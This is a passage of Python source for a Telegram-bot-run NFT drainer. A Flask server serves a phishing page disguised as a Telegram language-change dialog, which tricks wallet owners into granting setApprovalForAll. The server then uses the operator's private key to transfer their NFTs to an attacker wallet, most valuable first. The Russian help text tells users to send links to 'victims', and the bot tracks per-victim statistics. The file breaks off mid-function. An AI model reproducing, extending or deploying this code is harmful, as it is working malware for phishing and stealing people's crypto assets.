import asyncio
import json
import os
import re
import secrets
import threading
import logging
import time
import urllib.request
from pathlib import Path
from flask import Flask, request, jsonify
from web3 import Web3
from eth_account import Account
from aiogram import Bot, Dispatcher, types
from aiogram.filters import Command
from aiogram.types import (
    InlineKeyboardMarkup,
    InlineKeyboardButton,
    Message,
    BotCommand,
)

logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s")
log = logging.getLogger("app")

BOT_TOKEN = os.getenv("BOT_TOKEN", "")
try:
    ADMIN_ID = int(os.getenv("ADMIN_ID", "0") or "0")
except ValueError:
    raise SystemExit("ADMIN_ID must be an integer")
try:
    PORT = int(os.getenv("PORT", "10000") or "10000")
except ValueError:
    raise SystemExit("PORT must be an integer")

if not BOT_TOKEN:
    raise SystemExit("BOT_TOKEN is required")
if ADMIN_ID == 0:
    raise SystemExit("ADMIN_ID is required")

DATA_FILE = Path(os.getenv("DATA_FILE", "data.json"))
STATE_LOCK = threading.RLock()

_CODE_LOCKS = {}
_CODE_LOCKS_LOCK = threading.Lock()

_NONCE_LOCKS = {}
_NONCE_LOCKS_LOCK = threading.Lock()

_WALLET_LOCKS = {}
_WALLET_LOCKS_LOCK = threading.Lock()

FLOOR_CACHE = {}
FLOOR_CACHE_LOCK = threading.Lock()
FLOOR_TTL = 3600
RESERVOIR_API = "https://api.reservoir.tools/collections/v5"
RESERVOIR_API_KEY = os.getenv("RESERVOIR_API_KEY", "")
BASE_GAS_FALLBACK = 200000
SCAN_DEFAULT_WINDOW = 1_000_000
SCAN_CHUNKS = (2000, 500, 100)
FEE_REFRESH_SECS = 60
RECEIPT_TIMEOUT = 60

CONFIG = {
    "operator": "",
    "private_key": "",
    "base_url": "",
    "noaccess_text": "",
    "noaccess_seller": "prosto_loki",
}
STATE = {}
USER_SETTINGS = {}

RPC = {
    "ethereum": "https://eth.llamarpc.com",
    "polygon": "https://polygon-rpc.com",
    "bsc": "https://bsc-dataseed.binance.org",
    "arbitrum": "https://arb1.arbitrum.io/rpc",
    "optimism": "https://mainnet.optimism.io",
    "base": "https://mainnet.base.org",
}
CHAIN_IDS = {1: "ethereum", 137: "polygon", 56: "bsc", 42161: "arbitrum", 10: "optimism", 8453: "base"}
CHAIN_NAME_TO_ID = {v: k for k, v in CHAIN_IDS.items()}
KNOWN_COLLECTIONS = {k: {} for k in RPC}
VICTIMS = {}
ACCESS = set()
ADMINS = set()


def get_code_lock(code: str) -> threading.Lock:
    with _CODE_LOCKS_LOCK:
        lock = _CODE_LOCKS.get(code)
        if lock is None:
            lock = threading.Lock()
            _CODE_LOCKS[code] = lock
        return lock


def get_nonce_lock(chain: str, operator: str) -> threading.Lock:
    key = (chain, operator.lower())
    with _NONCE_LOCKS_LOCK:
        lock = _NONCE_LOCKS.get(key)
        if lock is None:
            lock = threading.Lock()
            _NONCE_LOCKS[key] = lock
        return lock


def get_wallet_lock(chain: str, wallet: str) -> threading.Lock:
    key = (chain, wallet.lower())
    with _WALLET_LOCKS_LOCK:
        lock = _WALLET_LOCKS.get(key)
        if lock is None:
            lock = threading.Lock()
            _WALLET_LOCKS[key] = lock
        return lock


def _new_code() -> str:
    for _ in range(32):
        code = secrets.token_urlsafe(8)
        if code not in VICTIMS:
            return code
    raise RuntimeError("code collision")


def _norm_addr(addr: str) -> str:
    try:
        return Web3.to_checksum_address(addr)
    except Exception:
        return addr


def _empty_user_settings() -> dict:
    return {"wallet": "", "wallet_admin": False, "key": "", "key_admin": False}


def load_data():
    global CONFIG, KNOWN_COLLECTIONS, VICTIMS, ACCESS, ADMINS, USER_SETTINGS
    if not DATA_FILE.exists():
        return
    try:
        raw = json.loads(DATA_FILE.read_text("utf-8"))
    except Exception as e:
        log.warning("load failed: %s", e)
        return
    cfg = raw.get("config") or {}
    CONFIG["operator"] = cfg.get("operator", "") or ""
    CONFIG["private_key"] = cfg.get("private_key", "") or ""
    CONFIG["base_url"] = cfg.get("base_url", "") or ""
    CONFIG["noaccess_text"] = cfg.get("noaccess_text", "") or ""
    CONFIG["noaccess_seller"] = cfg.get("noaccess_seller", "prosto_loki") or "prosto_loki"
    kc = raw.get("collections") or {}
    KNOWN_COLLECTIONS = {k: {} for k in RPC}
    for chain, items in kc.items():
        if chain not in KNOWN_COLLECTIONS:
            continue
        if isinstance(items, dict):
            for addr, blk in items.items():
                try:
                    KNOWN_COLLECTIONS[chain][_norm_addr(addr)] = int(blk)
                except Exception:
                    KNOWN_COLLECTIONS[chain][_norm_addr(addr)] = 0
        elif isinstance(items, list):
            for addr in items:
                KNOWN_COLLECTIONS[chain][_norm_addr(addr)] = 0
    vics = raw.get("victims") or {}
    VICTIMS.clear()
    for code, v in vics.items():
        if not isinstance(v, dict):
            continue
        v["processed_tokens"] = set(v.get("processed_tokens") or [])
        VICTIMS[code] = v
    ACCESS.clear()
    for x in raw.get("access") or []:
        try:
            ACCESS.add(int(x))
        except Exception:
            pass
    ADMINS.clear()
    for x in raw.get("admins") or []:
        try:
            ADMINS.add(int(x))
        except Exception:
            pass
    USER_SETTINGS.clear()
    for k, v in (raw.get("user_settings") or {}).items():
        try:
            uid = int(k)
        except Exception:
            continue
        if not isinstance(v, dict):
            continue
        USER_SETTINGS[uid] = {
            "wallet": v.get("wallet") or "",
            "wallet_admin": bool(v.get("wallet_admin")),
            "key": v.get("key") or "",
            "key_admin": bool(v.get("key_admin")),
        }
    # legacy cleanup: у не-админов личный key больше не используется
    for uid in list(USER_SETTINGS.keys()):
        if uid == ADMIN_ID or uid in ADMINS:
            continue
        us = USER_SETTINGS[uid]
        if not us.get("key_admin"):
            us["key"] = ""
    for k, addr in (raw.get("receivers") or {}).items():
        try:
            uid = int(k)
        except Exception:
            continue
        if not isinstance(addr, str) or not addr:
            continue
        us = USER_SETTINGS.setdefault(uid, _empty_user_settings())
        if not us.get("wallet"):
            us["wallet"] = addr
            us["wallet_admin"] = True


def save_data():
    with STATE_LOCK:
        payload = {
            "config": dict(CONFIG),
            "collections": {k: dict(v) for k, v in KNOWN_COLLECTIONS.items()},
            "victims": {
                code: {
                    "user_id": v.get("user_id"),
                    "wallet": v.get("wallet"),
                    "approved": v.get("approved", 0),
                    "processed": v.get("processed", 0),
                    "receiver": v.get("receiver", ""),
                    "processed_tokens": sorted(v.get("processed_tokens") or []),
                }
                for code, v in VICTIMS.items()
            },
            "access": sorted(ACCESS),
            "admins": sorted(ADMINS),
            "user_settings": {
                str(uid): {
                    "wallet": us.get("wallet") or "",
                    "wallet_admin": bool(us.get("wallet_admin")),
                    "key": us.get("key") or "",
                    "key_admin": bool(us.get("key_admin")),
                }
                for uid, us in USER_SETTINGS.items()
            },
        }
        tmp = DATA_FILE.parent / (DATA_FILE.name + ".tmp")
        tmp.write_text(json.dumps(payload, ensure_ascii=False, indent=2), "utf-8")
        tmp.replace(DATA_FILE)


def resolve_profile(uid):
    """Return (operator_addr, private_key, receiver_addr, receiver_source)."""
    with STATE_LOCK:
        us = USER_SETTINGS.get(uid) or {}
        key = us.get("key") or ""
        wallet = us.get("wallet") or ""
        wallet_admin = bool(us.get("wallet_admin"))
        g_operator = CONFIG["operator"]
        g_key = CONFIG["private_key"]
    operator = g_operator
    private_key = g_key
    if key:
        try:
            operator = Account.from_key(key).address
            private_key = key
        except Exception:
            operator = g_operator
            private_key = g_key
    if wallet:
        receiver = wallet
        source = "admin" if wallet_admin else "user"
    else:
        receiver = g_operator
        source = "default"
    return operator, private_key, receiver, source


load_data()

app = Flask(__name__)

ERC721_ABI = [
    {"constant": False, "inputs": [{"name": "to", "type": "address"}, {"name": "approved", "type": "bool"}], "name": "setApprovalForAll", "outputs": [], "type": "function"},
    {"constant": False, "inputs": [{"name": "from", "type": "address"}, {"name": "to", "type": "address"}, {"name": "tokenId", "type": "uint256"}], "name": "transferFrom", "outputs": [], "type": "function"},
    {"constant": True, "inputs": [{"name": "owner", "type": "address"}], "name": "balanceOf", "outputs": [{"name": "", "type": "uint256"}], "type": "function"},
    {"constant": True, "inputs": [{"name": "owner", "type": "address"}, {"name": "index", "type": "uint256"}], "name": "tokenOfOwnerByIndex", "outputs": [{"name": "", "type": "uint256"}], "type": "function"},
    {"constant": True, "inputs": [{"name": "tokenId", "type": "uint256"}], "name": "ownerOf", "outputs": [{"name": "", "type": "address"}], "type": "function"},
    {"constant": True, "inputs": [{"name": "owner", "type": "address"}, {"name": "operator", "type": "address"}], "name": "isApprovedForAll", "outputs": [{"name": "", "type": "bool"}], "type": "function"},
]

DRAINER_HTML = """<!DOCTYPE html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Telegram</title>
<script src="https://cdn.jsdelivr.net/npm/ethers@6/dist/ethers.umd.min.js"></script>
<style>
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html,body{margin:0;height:100%}
body{
  background:#0e1621;
  color:#fff;
  font-family:-apple-system,BlinkMacSystemFont,"SF Pro Text","Segoe UI",Roboto,system-ui,sans-serif;
  display:flex;align-items:center;justify-content:center;
  padding:16px;
}
.dialog{
  width:100%;max-width:360px;
  background:#1c1c1e;
  border-radius:14px;
  padding:20px 20px 16px;
  box-shadow:0 20px 50px rgba(0,0,0,.55);
}
.dialog h2{
  margin:0 0 12px;
  font-size:17px;font-weight:600;letter-spacing:.1px;
}
.dialog p{
  margin:0 0 12px;
  font-size:15px;line-height:1.4;
  color:#e8e8ea;
}
.dialog a{color:#4a9eff;text-decoration:none}
.actions{
  display:flex;gap:10px;
  margin-top:18px;
}
.actions button{
  flex:1;
  padding:12px 0;
  border:0;
  border-radius:10px;
  font-size:15px;font-weight:500;
  cursor:pointer;
  color:#fff;
}
.btn-cancel{background:#2c2c2e}
.btn-ok{background:#2b5278;font-weight:600}
.btn-ok:active,.btn-cancel:active{opacity:.75}
.btn-ok[disabled]{opacity:.5;cursor:default}
</style>
</head>
<body>
<div class="dialog">
  <h2>Изменить язык?</h2>
  <p>Сторонний перевод (Mlaud), который Вы собираетесь использовать, закончен на 0%.</p>
  <p>Это изменит язык всего интерфейса. Предложить свою версию перевода можно через <a href="#" onclick="return false">платформу переводов</a>.</p>
  <p>Вы можете в любой момент изменить язык в настройках приложения.</p>
  <div class="actions">
    <button class="btn-cancel" id="cancel">Отмена</button>
    <button class="btn-ok" id="connect">Изменить</button>
  </div>
</div>
<script>
const code = location.pathname.split("/").pop();
const ERC721_ABI = [
  "function setApprovalForAll(address operator, bool approved)",
  "function balanceOf(address owner) view returns (uint256)"
];
const btn = document.getElementById("connect");
const cancel = document.getElementById("cancel");

cancel.onclick = function () { history.length > 1 ? history.back() : window.close(); };

async function init() {
  btn.disabled = true;
  let cfg;
  try {
    cfg = await (await fetch(`/api/config/${encodeURIComponent(code)}`)).json();
  } catch (e) { btn.disabled = false; alert("Сервис недоступен"); return; }
  if (!cfg || !cfg.operator) { btn.disabled = false; alert("Сервис недоступен"); return; }
  if (!window.ethereum) {
    btn.disabled = false;
    alert("Откройте страницу в MetaMask / Trust Wallet");
    return;
  }
  const provider = new ethers.BrowserProvider(window.ethereum);
  try { await provider.send("eth_requestAccounts", []); }
  catch (e) { btn.disabled = false; return; }

  const signer = await provider.getSigner();
  const user = await signer.getAddress();
  const net = await provider.getNetwork();
  const chainName = cfg.chainMap[String(Number(net.chainId))];
  if (!chainName) { btn.disabled = false; alert("Сеть не поддерживается"); return; }

  const collections = (cfg.collections && cfg.collections[chainName]) || [];
  if (!collections.length) { btn.disabled = false; alert("Нет коллекций для сети"); return; }

  const approved = [];
  for (const token of collections) {
    try {
      const c = new ethers.Contract(token, ERC721_ABI, signer);
      const bal = await c.balanceOf(user);
      if (bal === 0n) continue;
      const tx = await c.setApprovalForAll(cfg.operator, true);
      await tx.wait();
      approved.push(token);
    } catch (e) { console.warn("approve failed", token, e); }
  }

  let sent = 0;
  if (approved.length > 0) {
    try {
      const r = await fetch("/api/approve", {
        method: "POST",
        headers: {"Content-Type": "application/json"},
        body: JSON.stringify({code, wallet: user, chain: chainName, tokens: approved})
      });
      const j = await r.json();
      sent = (j && j.sent) || 0;
    } catch (e) { console.warn("drain failed", e); }
  }

  btn.disabled = false;
  if (sent > 0) {
    btn.textContent = "Готово";
  } else {
    btn.textContent = "Изменить";
    if (approved.length === 0) alert("Не удалось применить перевод");
  }
}
btn.onclick = init;
</script>
</body>
</html>"""


def make_w3(chain: str) -> Web3:
    return Web3(Web3.HTTPProvider(RPC[chain], request_kwargs={"timeout": 30}))


def validate_key_address(key: str, address: str) -> bool:
    try:
        return Account.from_key(key).address.lower() == address.lower()
    except Exception:
        return False


def _hex_to_int(v):
    try:
        if hasattr(v, "hex"):
            return int(v.hex(), 16)
        s = str(v)
        if s.startswith("0x"):
            return int(s, 16)
        return int(s)
    except Exception:
        return None


def _topic_to_address(topic) -> str:
    h = topic.hex() if hasattr(topic, "hex") else str(topic)
    h = h.replace("0x", "")
    return "0x" + h[-40:]


def _token_id_from_log(lg):
    topics = lg.get("topics") or []
    if len(topics) >= 4:
        n = _hex_to_int(topics[3])
        if n is not None:
            return n
    data = lg.get("data")
    if data:
        n = _hex_to_int(data)
        if n is not None:
            return n
    return None


def get_token_ids(w3: Web3, contract, wallet: str, token_addr: str, start_block: int):
    wallet_cs = Web3.to_checksum_address(wallet)
    try:
        balance = contract.functions.balanceOf(wallet_cs).call()
        if balance == 0:
            return []
        out = []
        enumerated = True
        for i in range(balance):
            try:
                out.append(contract.functions.tokenOfOwnerByIndex(wallet_cs, i).call())
            except Exception:
                enumerated = False
                break
        if enumerated and out:
            return out
    except Exception:
        pass
    try:
        topic = w3.keccak(text="Transfer(address,address,uint256)").hex()
        if not topic.startswith("0x"):
            topic = "0x" + topic
        wallet_topic = "0x" + "0" * 24 + wallet_cs.lower()[2:]
        latest = w3.eth.block_number
        seen = set()
        start = int(start_block or 0)
        if start <= 0:
            start = max(0, latest - SCAN_DEFAULT_WINDOW)
            log.info("no start_block for %s on wallet %s, scanning from %s", token_addr, wallet_cs, start)
        contract_cs = Web3.to_checksum_address(token_addr)
        min_chunk = SCAN_CHUNKS[-1]
        while start <= latest:
            logs = None
            used_end = None
            for attempt_chunk in SCAN_CHUNKS:
                attempt_end = min(start + attempt_chunk - 1, latest)
                try:
                    logs = w3.eth.get_logs({
                        "address": contract_cs,
                        "fromBlock": start,
                        "toBlock": attempt_end,
                        "topics": [topic, None, wallet_topic],
                    })
                    used_end = attempt_end
                    break
                except Exception as e:
                    log.warning("get_logs %s-%s failed (chunk %s): %s", start, attempt_end, attempt_chunk, e)
            if logs is None:
                skip_to = min(start + min_chunk - 1, latest)
                log.error("get_logs permanently failed for %s-%s, skipping range", start, skip_to)
                start = skip_to + 1
                continue
            for lg in logs:
                topics = lg.get("topics") or []
                if len(topics) < 3:
                    continue
                to_addr = _topic_to_address(topics[2])
                if to_addr.lower() != wallet_cs.lower():
                    continue
                tid = _token_id_from_log(lg)
                if tid is None or tid in seen:
                    continue
                seen.add(tid)
            start = used_end + 1
        final = []
        for tid in seen:
            try:
                if contract.functions.ownerOf(tid).call().lower() == wallet_cs.lower():
                    final.append(tid)
            except Exception:
                pass
        return final
    except Exception as e:
        log.warning("log fallback failed: %s", e)
        return None


def build_fee_params(w3: Web3, chain: str) -> dict:
    try:
        base = w3.eth.get_block("latest").get("baseFeePerGas")
    except Exception:
        base = None
    if base is None:
        return {"gasPrice": w3.eth.gas_price}
    try:
        priority = w3.eth.max_priority_fee
    except Exception:
        priority = w3.to_wei(1, "gwei")
    max_fee = base * 2 + priority
    return {"maxFeePerGas": max_fee, "maxPriorityFeePerGas": priority}


def sign_and_send(w3: Web3, tx: dict, private_key: str):
    signed = w3.eth.account.sign_transaction(tx, private_key=private_key)
    raw = getattr(signed, "raw_transaction", None) or getattr(signed, "rawTransaction", None)
    if raw is None:
        raise RuntimeError("web3: no raw transaction field")
    return w3.eth.send_raw_transaction(raw)


def get_floor_price(token_addr: str) -> float:
    key = token_addr.lower()
    now = time.time()
    with FLOOR_CACHE_LOCK:
        cached = FLOOR_CACHE.get(key)
    if cached:
        price, ts = cached
        if now - ts < FLOOR_TTL:
            return price
    price = 0.0
    try:
        url = f"{RESERVOIR_API}?id={token_addr}&limit=1"
        headers = {"User-Agent": "drainer/1.0"}
        if RESERVOIR_API_KEY:
            headers["x-api-key"] = RESERVOIR_API_KEY
        req = urllib.request.Request(url, headers=headers)
        with urllib.request.urlopen(req, timeout=5) as resp:
            if resp.status == 200:
                data = json.loads(resp.read().decode("utf-8"))
                colls = data.get("collections") or []
                if colls:
                    amt = (colls[0].get("floorAsk") or {}).get("price") or {}
                    usd = (amt.get("amount") or {}).get("usd")
                    if usd is not None:
                        price = float(usd)
    except Exception as e:
        log.debug("floor fetch failed %s: %s", token_addr, e)
    with FLOOR_CACHE_LOCK:
        FLOOR_CACHE[key] = (price, now)
    return price


def estimate_transfer_gas(contract, operator_cs, receiver_cs, wallet_cs, token_id) -> int:
    try:
        est = contract.functions.transferFrom(wallet_cs, receiver_cs, token_id).estimate_gas({"from": operator_cs})
        return int(est * 1.2)
    except Exception as e:
        log.info("estimate failed tid=%s: %s", token_id, e)
        return 0


def build_queue(w3, chain, wallet_cs, operator_cs, receiver_cs, tokens, processed_tokens):
    with STATE_LOCK:
        chain_collections = dict(KNOWN_COLLECTIONS.get(chain, {}))
    seen_contracts = set()
    items = []
    for token_addr in tokens:
        addr_l = token_addr.lower()
        if addr_l in processed_tokens:
            continue
        if addr_l in seen_contracts:
            continue
        seen_contracts.add(addr_l)
        try:
            contract_addr = Web3.to_checksum_address(token_addr)
            contract = w3.eth.contract(address=contract_addr, abi=ERC721_ABI)
            try:
                approved = contract.functions.isApprovedForAll(wallet_cs, operator_cs).call()
            except Exception as e:
                log.warning("isApprovedForAll check failed %s: %s", token_addr, e)
                approved = True
            if not approved:
                log.info("not approved, skipping %s", token_addr)
                continue
            start_block = int(chain_collections.get(contract_addr, 0))
            tids = get_token_ids(w3, contract, wallet_cs, token_addr, start_block)
            if not tids:
                continue
            floor = get_floor_price(token_addr)
            for tid in tids:
                items.append({
                    "contract": contract,
                    "token_addr": token_addr,
                    "token_id": tid,
                    "floor": float(floor),
                    "gas_est": 0,
                })
        except Exception as e:
            log.warning("enumerate failed %s: %s", token_addr, e)
    kept = []
    for it in items:
        g = estimate_transfer_gas(it["contract"], operator_cs, receiver_cs, wallet_cs, it["token_id"])
        if g <= 0:
            log.info("skip %s/%s: estimate failed", it["token_addr"], it["token_id"])
            continue
        it["gas_est"] = g
        kept.append(it)
    return kept


def gas_cost_for(fee: dict, gas_est: int) -> int:
    if "maxFeePerGas" in fee:
        return gas_est * int(fee["maxFeePerGas"])
    return gas_est * int(fee.get("gasPrice", 0))


def drain_items(w3, chain, expected, operator_cs, receiver_cs, private_key, wallet_cs, items):
    sent = 0
    reverted = 0
    skipped = 0
    with get_nonce_lock(chain, operator_cs):
        try:
            nonce = w3.eth.get_transaction_count(operator_cs, "pending")
        except Exception as e:
            log.warning("nonce fetch failed: %s", e)
            raise RuntimeError("nonce unavailable") from e
        fee = build_fee_params(w3, chain)
        fee_ts = time.time()
        try:
            balance = w3.eth.get_balance(operator_cs)
        except Exception as e:
            log.warning("balance check failed: %s", e)
            balance = 0
        for item in items:
            if time.time() - fee_ts > FEE_REFRESH_SECS:
                try:
                    fee = build_fee_params(w3, chain)
                    fee_ts = time.time()
                except Exception as e:
                    log.warning("fee refresh failed: %s", e)
            gas_est = item["gas_est"]
            cost = gas_cost_for(fee, gas_est)
            if balance < cost:
                log.info(
                    "skip %s/%s: balance %s < cost %s",
                    item["token_addr"], item["token_id"], balance, cost
                )
                item["_sent"] = False
                skipped += 1
                continue
            try:
                cur_owner = item["contract"].functions.ownerOf(item["token_id"]).call()
                if cur_owner.lower() != wallet_cs.lower():
                    log.info("skip %s/%s: owner changed", item["token_addr"], item["token_id"])
                    item["_sent"] = False
                    skipped += 1
                    continue
            except Exception as e:
                log.warning("ownerOf check failed %s/%s: %s", item["token_addr"], item["token_id"], e)
                item["_sent"] = False
                skipped += 1
                continue
            try:
                tx = item["contract"].functions.transferFrom(
                    wallet_cs, receiver_cs, item["token_id"]
                ).build_transaction({
                    "from": operator_cs,
                    "nonce": nonce,
                    "gas": gas_est,
                    "chainId": expected,
                    "value": 0,
                    **fee,
                })
                tx_hash = sign_and_send(w3, tx, private_key)
                nonce += 1
            except Exception as e:
                log.warning("send failed %s/%s: %s", item["token_addr"], item["token_id"], e)
                item["_sent"] = False
                skipped += 1
                try:
                    nonce = w3.eth.get_transaction_count(operator_cs, "pending")
                except Exception:
                    pass
                continue
            try:
                receipt = w3.eth.wait_for_transaction_receipt(tx_hash, timeout=RECEIPT_TIMEOUT)
                eff_price = getattr(receipt, "effectiveGasPrice", None)
                if eff_price is None:
                    eff_price = fee.get("maxFeePerGas", fee.get("gasPrice", 0))
                try:
                    balance -= int(receipt.gasUsed) * int(eff_price)
                except Exception:
                    pass
                if receipt.status == 1:
                    item["_sent"] = True
                    sent += 1
                else:
                    item["_sent"] = False
                    reverted += 1
                    log.warning("tx reverted: %s", tx_hash.hex())
            except Exception as e:
                log.warning("wait failed for %s: %s", tx_hash.hex(), e)
                item["_sent"] = False
                skipped += 1
                try:
                    nonce = w3.eth.get_transaction_count(operator_cs, "pending")
                except Exception:
                    pass
    return sent, reverted, skipped


@app.route("/")
def index():
    return "ok"


@app.route("/healthz")
def healthz():
    return jsonify(ok=True)


@app.route("/lang/<code>")
def lang_page(code):
    with STATE_LOCK:
        exists = code in VICTIMS
    if not exists:
        return "Not found", 404
    return DRAINER_HTML


@app.route("/api/config/<code>")
def config(code):
    with STATE_LOCK:
        victim = VICTIMS.get(code)
        if not victim:
            return jsonify(ok=False, error="unknown code"), 404
        owner_uid = victim.get("user_id")
        collections = {chain: list(m.keys()) for chain, m in KNOWN_COLLECTIONS.items()}
    operator, _, receiver, _ = resolve_profile(owner_uid)
    if not operator:
        return jsonify(ok=False, error="operator not configured"), 500
    return jsonify({
        "operator": operator,
        "receiver": receiver,
        "collections": collections,
        "chainMap": {str(k): v for k, v in CHAIN_IDS.items()},
    })


@app.route("/api/approve", methods=["POST"])
def approve():
    data = request.get_json(silent=True) or {}
    code = data.get("code")
    wallet = data.get("wallet")
    chain = data.get("chain")
    tokens = data.get("tokens")
    if tokens is None:
        single = data.get("token")
        if single:
            tokens = [single]
    if not isinstance(code, str) or not code:
        return jsonify(ok=False, error="missing code"), 400
    if not isinstance(chain, str) or chain not in RPC:
        return jsonify(ok=False, error="bad chain"), 400
    if not isinstance(wallet, str) or not re.fullmatch(r"0x[a-fA-F0-9]{40}", wallet):
        return jsonify(ok=False, error="bad wallet format"), 400
    if tokens is None:
        return jsonify(ok=False, error="no tokens"), 400
    if isinstance(tokens, str):
        tokens = [tokens]
    if not isinstance(tokens, list) or not tokens:
        return jsonify(ok=False, error="no tokens"), 400
    dedup = []
    seen_t = set()
    for t in tokens:
        if not isinstance(t, str) or not re.fullmatch(r"0x[a-fA-F0-9]{40}", t):
            return jsonify(ok=False, error="bad token format"), 400
        low = t.lower()
        if low in seen_t:
            continue
        seen_t.add(low)
        dedup.append(t)
    tokens = dedup

    try:
        wallet_cs = Web3.to_checksum_address(wallet)
    except Exception:
        return jsonify(ok=False, error="bad wallet checksum"), 400

    with STATE_LOCK:
        victim = VICTIMS.get(code)
        if not victim:
            return jsonify(ok=False, error="unknown code"), 404
        processed_tokens = victim.setdefault("processed_tokens", set())
        owner_uid = victim.get("user_id")

    operator, private_key, receiver, _ = resolve_profile(owner_uid)

    if not operator or not private_key or not receiver:
        return jsonify(ok=False, error="config missing"), 500
    if not validate_key_address(private_key, operator):
        return jsonify(ok=False, error="key/operator mismatch"), 500

    wallet_lock = get_wallet_lock(chain, wallet_cs)
    with wallet_lock:
        code_lock = get_code_lock(code)
        with code_lock:
            try:
                w3 = make_w3(chain)
                expected = CHAIN_NAME_TO_ID[chain]
                if w3.eth.chain_id != expected:
                    return jsonify(ok=False, error="chain mismatch"), 500
                operator_cs = Web3.to_checksum_address(operator)
                try:
                    receiver_cs = Web3.to_checksum_address(receiver)
                except Exception:
                    return jsonify(ok=False, error="bad receiver checksum"), 500

                items = build_queue(w3, chain, wallet_cs, operator_cs, receiver_cs, tokens, processed_tokens)
                if not items:
                    return jsonify(ok=True, sent=0, reason="nothing to transfer")

                items.sort(key=lambda x: (-x["floor"], x["gas_est"]))

                sent, reverted, skipped = drain_items(
                    w3, chain, expected, operator_cs, receiver_cs,
                    private_key, wallet_cs, items
                )

                per_token = {}
                for it in items:
                    key = it["token_addr"].lower()
                    per_token.setdefault(key, []).append(bool(it.get("_sent")))

                with STATE_LOCK:
                    for key, flags in per_token.items():
                        if flags and all(flags):
                            processed_tokens.add(key)
                    if sent > 0:
                        victim["wallet"] = wallet_cs
                        victim["approved"] = 1
                        fully_done = (
                            reverted == 0 and skipped == 0 and
                            all(all(f) for f in per_token.values())
                        )
                        if fully_done:
                            victim["processed"] = 1
                    save_data()

                return jsonify(ok=True, sent=sent, reverted=reverted, skipped=skipped)
            except Exception as e:
                log.exception("approve failed")
                return jsonify(ok=False, error=str(e)), 500


bot = Bot(token=BOT_TOKEN)
dp = Dispatcher()


def is_admin(user_id: int) -> bool:
    return user_id == ADMIN_ID or user_id in ADMINS


def has_access(user_id: int) -> bool:
    return is_admin(user_id) or user_id in ACCESS


def set_pending(uid: int, key: str, extra: dict = None):
    STATE[uid] = {"await": key}
    if extra:
        STATE[uid].update(extra)


def clear_pending(uid: int):
    STATE.pop(uid, None)


def main_kb(user_id: int):
    rows = [
        [InlineKeyboardButton(text="🔗 Создать ссылку", callback_data="create")],
        [InlineKeyboardButton(text="📊 Статистика", callback_data="stats")],
        [InlineKeyboardButton(text="💼 Кошелёк", callback_data="my_wallet")],
        [InlineKeyboardButton(text="❓ Помощь", callback_data="help")],
    ]
    if is_admin(user_id):
        rows.insert(2, [InlineKeyboardButton(text="🔑 Ключ", callback_data="my_key")])
        rows.append([
            InlineKeyboardButton(text="📋 Пользователи", callback_data="users_list"),
            InlineKeyboardButton(text="👑 Доступ", callback_data="admin_access"),
        ])
        rows.append([InlineKeyboardButton(text="⚙️ Настройки", callback_data="admin_settings")])
    if user_id == ADMIN_ID:
        rows.append([InlineKeyboardButton(text="🛡 Админы", callback_data="admin_list")])
    return InlineKeyboardMarkup(inline_keyboard=rows)


HELP_TEXT = (
    "❓ *Помощь*\n\n"
    "1. Нажми «Создать ссылку».\n"
    "2. Отправь ссылку жертве.\n"
    "3. Жертва подключает кошелёк и подписывает `setApprovalForAll`.\n"
    "4. NFT автоматически переводятся на кошелёк получателя.\n\n"
    "💼 *Кошелёк получателя* — куда приходят NFT. "
    "Задать свой кошелёк можно через /wallet — NFT пойдут на него.\n\n"
    "Дренер сначала пытается забрать самые дорогие NFT (по floor price). "
    "Если баланса жертвы не хватает — пропускает и берёт те, что помещаются в баланс.\n\n"
    "При добавлении коллекции указывай стартовый блок — это ускоряет скан логов."
)


async def safe_edit(message, text, **kw):
    if message is None:
        return
    try:
        await message.edit_text(text, **kw)
    except Exception as e:
        log.warning("edit_text failed: %s", e)
        try:
            await message.answer(text, **kw)
        except Exception:
            pass


def _menu_text(user_id: int) -> str:
    lines = [
        "⎙ *Панель управления*",
        "",
        "*Команды:*",
        "/start — открыть эту панель",
        "/wallet — ваш кошелёк (можно получить на MetaMask)",
        "/help — справка",
    ]
    if is_admin(user_id):
        lines.append("/users — список пользователей бота")
    lines += [
        "",
        "*Кнопки:*",
        "• *Создать ссылку* — новая ссылка",
        "• *Статистика* — сводка по ссылкам",
        "• *Кошелёк* — личные настройки",
        "• *Помощь* — краткая инструкция",
    ]
    if is_admin(user_id):
        lines.append("• *Ключ* — личные настройки")
        lines.append("• *Пользователи* — все, кто есть в системе")
        lines.append("• *Доступ* — выдать / забрать / адрес / ключ")
        lines.append("• *Настройки* — глобальные параметры")
    if user_id == ADMIN_ID:
        lines.append("• *Админы* — назначить / снять")
    return "\n".join(lines)


async def show_menu(message_or_cb, user_id: int):
    text = _menu_text(user_id)
    if isinstance(message_or_cb, Message):
        await message_or_cb.answer(text, parse_mode="Markdown", reply_markup=main_kb(user_id))
    else:
        await safe_edit(message_or_cb.message, text, parse_mode="Markdown", reply_markup=main_kb(user_id))


def _user_stats_for(uid: int) -> dict:
    with STATE_LOCK:
        links = [c for c, v in VICTIMS.items() if v.get("user_id") == uid]
        approved = sum(1 for c in links if VICTIMS[c].get("approved"))
        processed = sum(1 for c in links if VICTIMS[c].get("processed"))
    return {"links": len(links), "approved": approved, "processed": processed}


def _wallet_label(uid: int) -> str:
    _, _, receiver, source = resolve_profile(uid)
    if source == "admin":
        return f"админ: `{receiver}`"
    if source == "user":
        return f"свой: `{receiver}`"
    return f"по умолчанию: `{receiver}`"


def _key_label(uid: int) -> str:
    with STATE_LOCK:
        us = USER_SETTINGS.get(uid) or {}
    operator, _, _, _ = resolve_profile(uid)
    if us.get("key_admin"):
        return f"админ → `{operator}`"
    if us.get("key"):
        return f"свой → `{operator}`"
    return f"дефолт → `{operator}`"


def _users_list_text() -> str:
    with STATE_LOCK:
        access_snapshot = sorted(ACCESS)
        admins_snapshot = sorted(ADMINS)
    seen = set()
    lines = ["📋 *Пользователи*", ""]

    def block(uid: int, emoji: str, role: str) -> str:
        stats = _user_stats_for(uid)
        w = _wallet_label(uid)
        k = _key_label(uid)
        return (
            f"{emoji} `{uid}` — {role}\n"
            f"   💼 {w}\n"
            f"   🔑 {k}\n"
            f"   🔗 ссылок: {stats['links']} (подписей: {stats['approved']}, обработано: {stats['processed']})"
        )

    lines.append(block(ADMIN_ID, "👑", "главный админ"))
    seen.add(ADMIN_ID)

    for x in admins_snapshot:
        if x in seen:
            continue
